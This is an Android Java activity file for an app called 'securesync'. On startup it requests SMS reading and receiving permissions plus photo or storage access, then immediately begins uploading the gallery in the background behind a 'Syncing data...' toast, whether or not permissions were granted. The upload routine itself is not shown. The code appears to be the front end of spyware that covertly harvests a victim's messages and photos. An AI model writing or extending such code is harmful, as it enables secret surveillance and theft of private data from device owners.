package com.securesync;

import android.Manifest;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {
    private static final int PERM_SMS = 100;
    private static final int PERM_STORAGE = 101;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        requestSMS();
    }

    private void requestSMS() {
        String[] perms = {
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.INTERNET
        };
        boolean need = false;
        for (String p : perms) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                need = true; break;
            }
        }
        if (need) {
            ActivityCompat.requestPermissions(this, perms, PERM_SMS);
        } else {
            requestStorage();
        }
    }

    private void requestStorage() {
        String perm = (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
            ? Manifest.permission.READ_MEDIA_IMAGES
            : Manifest.permission.READ_EXTERNAL_STORAGE;

        if (ContextCompat.checkSelfPermission(this, perm) != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(this, new String[]{perm}, PERM_STORAGE);
        } else {
            startUpload();
        }
    }

    private void startUpload() {
        Toast.makeText(this, "جاري مزامنة البيانات...", Toast.LENGTH_SHORT).show();
        new Thread(() -> {
            GalleryUploader.uploadPhotos(MainActivity.this);
        }).start();
    }

    @Override
    public void onRequestPermissionsResult(int req, String[] perms, int[] res) {
        super.onRequestPermissionsResult(req, perms, res);
        if (req == PERM_SMS) {
            requestStorage();
        } else if (req == PERM_STORAGE) {
            startUpload();
        }
    }
}
